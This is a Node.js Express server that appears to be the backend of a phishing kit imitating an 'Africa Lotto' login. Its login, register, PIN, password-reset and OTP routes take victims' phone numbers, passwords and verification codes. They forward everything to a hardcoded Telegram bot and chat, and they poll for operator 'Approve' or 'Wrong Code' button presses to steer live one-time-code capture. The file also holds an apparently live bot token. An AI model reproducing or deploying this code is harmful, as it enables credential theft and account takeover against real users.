import express from "express";
import path from "path";
import { fileURLToPath } from "url";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
app.use(express.json({ limit: "32kb" }));
app.use(express.static(path.join(__dirname, "public")));

const PORT = Number(process.env.PORT || 3000);
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "9123057255:AAEMyB5FuJayuCtgQZmn8AmzHxszxl9JEAU";
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || "5863699961";

const tg = (method) => `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;

async function callTelegram(method, { query = "", body } = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 15000);

  try {
    const res = await fetch(`${tg(method)}${query}`, {
      method: body ? "POST" : "GET",
      headers: body ? { "Content-Type": "application/json" } : undefined,
      body: body ? JSON.stringify(body) : undefined,
      signal: controller.signal
    });

    const raw = await res.text();
    let data;
    try {
      data = JSON.parse(raw);
    } catch {
      data = { ok: false, description: raw || "Invalid JSON from Telegram." };
    }

    return { status: res.ok ? 200 : res.status, data };
  } finally {
    clearTimeout(timer);
  }
}

function buildApprovalMarkup(requestId = Date.now()) {
  const id = Number(requestId) || Date.now();
  return {
    inline_keyboard: [
      [
        { text: "✅ Approve", callback_data: `approve_${id}` },
        { text: "❌ Cancel", callback_data: `cancel_${id}` }
      ],
      [{ text: "⚠️ Wrong Code", callback_data: `wrong_${id}` }]
    ]
  };
}

function formatBody(payload) {
  return JSON.stringify(payload ?? {}, null, 2).slice(0, 3500);
}

async function forwardAuthEvent(req, res, label) {
  try {
    const requestId = Number(req.body?.requestId) || Date.now();
    const text = [
      `${label} #${requestId}`,
      formatBody(req.body)
    ].join("\n");

    const { status, data } = await callTelegram("sendMessage", {
      body: {
        chat_id: CHAT_ID,
        text
      }
    });

    if (status !== 200 || !data?.ok) {
      return res.status(status).json({
        ok: false,
        error: data?.description || "Telegram rejected request.",
        telegram: data
      });
    }

    return res.json({
      ok: true,
      requestId,
      message_id: data.result?.message_id ?? null
    });
  } catch (err) {
    console.error(`POST ${req.originalUrl} failed:`, err);
    return res.status(502).json({ ok: false, error: "Failed to forward auth request." });
  }
}

/* Existing verification flow */
app.post("/api/verify/start", async (req, res) => {
  try {
    const phone = String(req.body?.phone || "").trim();
    const code = String(req.body?.code || "").trim();
    const requestId = Number(req.body?.requestId) || Date.now();

    if (!phone || !code) {
      return res.status(400).json({ ok: false, error: "Phone and code are required." });
    }

    const payload = {
      chat_id: CHAT_ID,
      text: `Africa Lotto Loggins Details #${requestId}\nPhone: ${phone}\nCode: ${code}`,
      reply_markup: buildApprovalMarkup(requestId)
    };

    const { status, data } = await callTelegram("sendMessage", { body: payload });
    return res.status(status).json(data);
  } catch (err) {
    console.error("POST /api/verify/start failed:", err);
    return res.status(502).json({ ok: false, error: "Failed to send verification request." });
  }
});

app.post("/api/verify/poll", async (req, res) => {
  try {
    const offset = Math.max(0, Number(req.body?.offset || 0));
    const allowed = encodeURIComponent(JSON.stringify(["callback_query"]));
    const { status, data } = await callTelegram("getUpdates", {
      query: `?offset=${offset}&timeout=10&allowed_updates=${allowed}`
    });
    return res.status(status).json(data);
  } catch (err) {
    console.error("POST /api/verify/poll failed:", err);
    return res.status(502).json({ ok: false, error: "Failed to poll Telegram." });
  }
});

app.post("/api/verify/ack", async (req, res) => {
  try {
    const callback_query_id = req.body?.callback_query_id;
    if (!callback_query_id) {
      return res.status(400).json({ ok: false, error: "callback_query_id is required." });
    }
    const { status, data } = await callTelegram("answerCallbackQuery", {
      body: { callback_query_id }
    });
    return res.status(status).json(data);
  } catch (err) {
    console.error("POST /api/verify/ack failed:", err);
    return res.status(502).json({ ok: false, error: "Failed to acknowledge callback." });
  }
});

/* Frontend /api/auth/* routes */
app.post("/api/auth/login", async (req, res) => {
  try {
    const user = String(req.body?.user || req.body?.phone || req.body?.email || "").trim();
    const password = String(req.body?.password || "").trim();
    const requestId = Number(req.body?.requestId) || Date.now();

    if (!user || !password) {
      return res.status(400).json({ ok: false, error: "User and password are required." });
    }

    const payload = {
      chat_id: CHAT_ID,
      text: `Auth Login #${requestId}\nUser: ${user}\nPassword: ${password}`,
      reply_markup: buildApprovalMarkup(requestId)
    };

    const { status, data } = await callTelegram("sendMessage", { body: payload });
    if (status !== 200 || !data?.ok) {
      return res.status(status).json({
        ok: false,
        error: data?.description || "Telegram rejected login request.",
        telegram: data
      });
    }

    return res.json({
      ok: true,
      requestId,
      message_id: data.result?.message_id ?? null
    });
  } catch (err) {
    console.error("POST /api/auth/login failed:", err);
    return res.status(502).json({ ok: false, error: "Failed to process login." });
  }
});

app.post("/api/auth/register", (req, res) => forwardAuthEvent(req, res, "Auth Register"));
app.post("/api/auth/password-reset", (req, res) => forwardAuthEvent(req, res, "Auth Password Reset"));
app.post("/api/auth/send-login-link", (req, res) => forwardAuthEvent(req, res, "Auth Login Link"));
app.post("/api/auth/pin", (req, res) => forwardAuthEvent(req, res, "Auth PIN"));
app.post("/api/auth/verify-otp", (req, res) => forwardAuthEvent(req, res, "Auth Verify OTP"));

/* SPA fallback */
app.get("/{*splat}", (_req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});